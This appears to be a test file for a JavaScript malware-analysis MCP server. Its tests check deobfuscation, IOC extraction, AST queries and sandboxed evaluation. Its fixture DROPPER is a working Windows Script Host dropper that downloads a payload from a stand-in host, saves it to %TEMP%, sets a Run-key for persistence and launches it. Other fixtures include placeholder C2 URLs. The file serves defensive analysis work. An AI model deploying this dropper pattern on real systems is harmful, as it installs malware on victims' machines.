import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { after, before, describe, test } from 'node:test';
import { fileURLToPath } from 'node:url';
import { Client } from '@modelcontextprotocol/sdk/client/index.js';
import { StdioClientTransport } from '@modelcontextprotocol/sdk/client/stdio.js';
import { InMemoryTransport } from '@modelcontextprotocol/sdk/inMemory.js';
import JavaScriptObfuscator from 'javascript-obfuscator';
import { createServer } from '../src/server.ts';
import { SampleStore } from '../src/store.ts';

type ToolResult = { content: { type: string; text: string }[]; isError?: boolean };
const text = (r: unknown) => (r as ToolResult).content.map((c) => c.text).join('\n');
const json = (r: unknown) => JSON.parse(text(r).split('\n').filter((l) => !/^NOTE: /.test(l)).slice(1).join('\n'));

const DROPPER = `var shell = new ActiveXObject("WScript.Shell");
var http = new ActiveXObject("MSXML2.ServerXMLHTTP.6.0");
var url = "http://update-check.example.invalid/payload.bin";
http.open("GET", url, false); http.send();
var s = new ActiveXObject("ADODB.Stream"); s.Type = 1; s.Open(); s.Write(http.responseBody);
s.SaveToFile(shell.ExpandEnvironmentStrings("%TEMP%") + "\\\\upd.exe", 2);
shell.RegWrite("HKCU\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run\\\\Updater", "upd.exe", "REG_SZ");
shell.Run("cmd.exe /c start upd.exe", 0, false);`;

describe('jsa MCP server (in-memory)', { timeout: 300_000 }, () => {
  let dir: string;
  let client: Client;
  let id: string;

  before(async () => {
    dir = fs.mkdtempSync(path.join(os.tmpdir(), 'jsa-mcp-'));
    const { server } = createServer({ store: new SampleStore(dir), sandboxEval: true, progressIntervalMs: 50 });
    const [ct, st] = InMemoryTransport.createLinkedPair();
    await server.connect(st);
    client = new Client({ name: 'test', version: '1' });
    await client.connect(ct);
  });
  after(async () => {
    await client.close();
    fs.rmSync(dir, { recursive: true, force: true });
  });

  test('lists the tools, resources and prompt', async () => {
    const tools = (await client.listTools()).tools.map((t) => t.name).sort();
    assert.deepEqual(tools, ['analyze_batch', 'analyze_sample', 'get_layer_code', 'get_report', 'list_samples', 'query_ast', 'sandbox_eval', 'search_code', 'transform_layer']);
    assert.ok((await client.listPrompts()).prompts.some((p) => p.name === 'analyze-js-sample'));
    assert.ok((await client.listResourceTemplates()).resourceTemplates.length >= 2);
  });

  test('analyze_sample on obfuscated content', async () => {
    const code = JavaScriptObfuscator.obfuscate(DROPPER, { compact: true, stringArray: true, stringArrayThreshold: 1, stringArrayEncoding: ['rc4'], seed: 7 }).getObfuscatedCode();
    const r = await client.callTool({ name: 'analyze_sample', arguments: { content: code, name: 'dropper.js' } });
    assert.ok(!(r as ToolResult).isError, text(r));
    assert.match(text(r), /untrusted data/);
    const s = json(r);
    id = s.sample_id;
    assert.match(id, /^[0-9a-f]{16}$/);
    assert.ok(s.families.some((f: { id: string }) => f.id === 'obfuscator-io'));
    assert.ok(s.iocs.url.includes('http://update-check.example.invalid/payload.bin'));
    assert.ok(s.hits.some((h: { rule: string }) => h.rule.startsWith('wsh-')));
  });

  test('long tools send progress heartbeats when asked', async () => {
    const ticks: string[] = [];
    // A Function wrapper goes through the unwrapper child process: the analysis yields, so heartbeats go out.
    const wrapped = `Function(${JSON.stringify(DROPPER)})();`;
    const r = await client.callTool({ name: 'analyze_sample', arguments: { content: wrapped, name: 'p.js' } }, undefined, {
      onprogress: (p) => { ticks.push(String(p.message)); },
      resetTimeoutOnProgress: true,
    });
    assert.ok(!(r as ToolResult).isError);
    assert.ok(ticks.length >= 1 && ticks.every((t) => /^analyze_sample: \d+ s$/.test(t)), JSON.stringify(ticks));
  });

  test('get_report sections, paging and filters', async () => {
    const hits = json(await client.callTool({ name: 'get_report', arguments: { sample_id: id, section: 'hits', rule: 'wsh-', limit: 3 } }));
    assert.ok(hits.total >= 3 && hits.items.length === 3 && hits.items.every((h: { line: number }) => h.line >= 1));
    const iocs = json(await client.callTool({ name: 'get_report', arguments: { sample_id: id, section: 'iocs', ioc_type: 'url' } }));
    assert.ok(iocs.items.every((i: { type: string }) => i.type === 'url'));
    const bad = await client.callTool({ name: 'get_report', arguments: { sample_id: '0000000000000000', section: 'summary' } });
    assert.ok((bad as ToolResult).isError);
  });

  test('get_layer_code pages by line and by character', async () => {
    const summary = json(await client.callTool({ name: 'get_report', arguments: { sample_id: id, section: 'layers' } }));
    const deob = summary.find((l: { kind: string }) => l.kind === 'deobfuscated');
    const page = text(await client.callTool({ name: 'get_layer_code', arguments: { sample_id: id, layer_id: deob.id, start_line: 1, max_lines: 3 } }));
    assert.match(page, /lines 1-3 of \d+\. Next: start_line=4\./);
    const chars = text(await client.callTool({ name: 'get_layer_code', arguments: { sample_id: id, layer_id: 'L0', start_char: 0, max_chars: 50 } }));
    assert.match(chars, /chars 0-50 of \d+\. Next: start_char=50\./);
  });

  test('search_code and query_ast', async () => {
    const s = json(await client.callTool({ name: 'search_code', arguments: { sample_id: id, pattern: 'ADODB.Stream' } }));
    assert.ok(s.some((m: { layer: string; line: number }) => m.layer !== 'L0' && m.line >= 1));
    const deob = json(await client.callTool({ name: 'get_report', arguments: { sample_id: id, section: 'layers' } })).find((l: { kind: string }) => l.kind === 'deobfuscated').id;
    const q = json(await client.callTool({ name: 'query_ast', arguments: { sample_id: id, layer_id: deob, selector: 'NewExpression[callee.name="ActiveXObject"] > Literal' } }));
    assert.deepEqual(q.map((m: { snippet: string }) => m.snippet).sort(), ['"ADODB.Stream"', '"MSXML2.ServerXMLHTTP.6.0"', '"WScript.Shell"']);
    const bad = await client.callTool({ name: 'query_ast', arguments: { sample_id: id, layer_id: deob, selector: 'Call[[[' } });
    assert.ok((bad as ToolResult).isError);
  });

  test('transform_layer: rename, replace_text, inline_decoders, extract', async () => {
    const code = `var T=["http://c2.example.invalid/a","/u/f","child_process"];function D(i){return T[i];}
var p=[D(0),D(1),D(2),D(0),D(1)]; Function("x", "var hidden = 'http://nested.example.invalid/stage3'; return hidden + x;")(1);`;
    const r = json(await client.callTool({ name: 'analyze_sample', arguments: { content: code, name: 't.js', unwrap: false } }));
    const sid = r.sample_id;
    const inl = json(await client.callTool({ name: 'transform_layer', arguments: { sample_id: sid, layer_id: 'L0', action: 'inline_decoders' } }));
    assert.equal(inl[0].id, 'L0.1');
    const ren = json(await client.callTool({ name: 'transform_layer', arguments: { sample_id: sid, layer_id: 'L0.1', action: 'rename', from: 'T', to: 'stringTable' } }));
    assert.equal(ren[0].id, 'L0.1.0');
    const rep = await client.callTool({ name: 'transform_layer', arguments: { sample_id: sid, layer_id: 'L0.1.0', action: 'replace_text', find: 'nope', replace: 'x' } });
    assert.ok((rep as ToolResult).isError);
    const ext = json(await client.callTool({ name: 'transform_layer', arguments: { sample_id: sid, layer_id: 'L0', action: 'extract' } }));
    assert.ok(ext[0].executed === false && ext[0].kind === 'unwrap-function');
    assert.ok(ext[0].new_iocs.some((i: string) => i.includes('nested.example.invalid')));
    const code10 = text(await client.callTool({ name: 'get_layer_code', arguments: { sample_id: sid, layer_id: 'L0.1.0' } }));
    assert.match(code10, /var stringTable=\[/);
    assert.match(code10, /return stringTable\[i\]/);
    assert.match(code10, /"http:\/\/c2\.example\.invalid\/a"/);
  });

  test('transform_layer unflatten', async () => {
    const code = `function W(){}\nvar log = [];\nfunction* g(a, b, S = {}) { while (a + b !== 0) { switch (a + b) { case 3: log.push("http://first.example.invalid/"); a += 4; break; case 7: log.push("second"); a = 0; b = 0; break; } } }\ng(1, 2).next();`;
    const r = json(await client.callTool({ name: 'analyze_sample', arguments: { content: code, name: 'f.js', unwrap: false } }));
    const steps = json(await client.callTool({ name: 'get_report', arguments: { sample_id: r.sample_id, section: 'steps' } }));
    assert.ok(steps.some((s: { step: string; changed: boolean }) => s.step === 'unflatten' && s.changed), 'pipeline already unflattened it');
    const again = await client.callTool({ name: 'transform_layer', arguments: { sample_id: r.sample_id, layer_id: 'L0', action: 'unflatten' } });
    assert.match(text(again), /unflatten: 1 entries unflattened in 1 machine/);
  });

  test('transform_layer inline_scope_decoders', async () => {
    const code = `var T = "xhttp://scope.example.invalid/q";\nfunction F(R = { G: {} }) { R.G.dec = function (a, b) { return T.slice(a, a + b); }; return [(1, R.G.dec)(1, 33), (1, R.G.dec)(1, 4), (1, R.G.dec)(34, 1)]; }\nvar v = F();`;
    const r = json(await client.callTool({ name: 'analyze_sample', arguments: { content: code, name: 's.js', unwrap: false } }));
    const t2 = await client.callTool({ name: 'transform_layer', arguments: { sample_id: r.sample_id, layer_id: 'L0', action: 'inline_scope_decoders' } });
    assert.match(text(t2), /G\.dec: 3\/3 inlined/);
    assert.ok(json(t2)[0].new_iocs.some((i: string) => i.includes('scope.example.invalid')), text(t2));
  });

  test('sandbox_eval runs pure expressions only', async () => {
    const r = json(await client.callTool({ name: 'analyze_sample', arguments: { content: 'var T=["x","y"]; function D(i){return T[i].toUpperCase();}\nrun(D(0));', name: 'e.js', unwrap: false } }));
    const ok = await client.callTool({ name: 'sandbox_eval', arguments: { sample_id: r.sample_id, layer_id: 'L0', define: ['D'], expression: '[D(0), D(1)].join("-")' } });
    assert.equal(json(ok), 'X-Y');
    const bad = await client.callTool({ name: 'sandbox_eval', arguments: { sample_id: r.sample_id, layer_id: 'L0', expression: 'require("fs")' } });
    assert.ok((bad as ToolResult).isError && /impure.*require/.test(text(bad)));
  });

  test('reports persist across server instances', async () => {
    const { server } = createServer({ store: new SampleStore(dir) });
    const [ct, st] = InMemoryTransport.createLinkedPair();
    await server.connect(st);
    const c2 = new Client({ name: 'test2', version: '1' });
    await c2.connect(ct);
    const list = json(await c2.callTool({ name: 'list_samples', arguments: {} }));
    assert.ok(list.some((s: { id: string }) => s.id === id));
    const code = text(await c2.callTool({ name: 'get_layer_code', arguments: { sample_id: id, layer_id: 'L0', max_lines: 1 } }));
    assert.match(code, /L0 \(input\)/);
    assert.ok(!(await c2.listTools()).tools.some((t) => t.name === 'sandbox_eval'), 'sandbox_eval is off by default');
    await c2.close();
  });
});

describe('jsa MCP server (stdio)', { timeout: 120_000 }, () => {
  test('stdout carries only protocol messages', async () => {
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'jsa-mcp-stdio-'));
    const transport = new StdioClientTransport({
      command: process.execPath,
      args: [fileURLToPath(new URL('../src/index.ts', import.meta.url))],
      env: { ...process.env, JSA_STORE_DIR: dir } as Record<string, string>,
      stderr: 'ignore',
    });
    const client = new Client({ name: 'stdio-test', version: '1' });
    try {
      await client.connect(transport);
      const r = await client.callTool({ name: 'analyze_sample', arguments: { content: DROPPER, name: 'plain.js' } });
      assert.ok(!(r as ToolResult).isError, text(r));
      assert.ok(json(r).iocs.url.includes('http://update-check.example.invalid/payload.bin'));
    } finally {
      await client.close();
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });
});
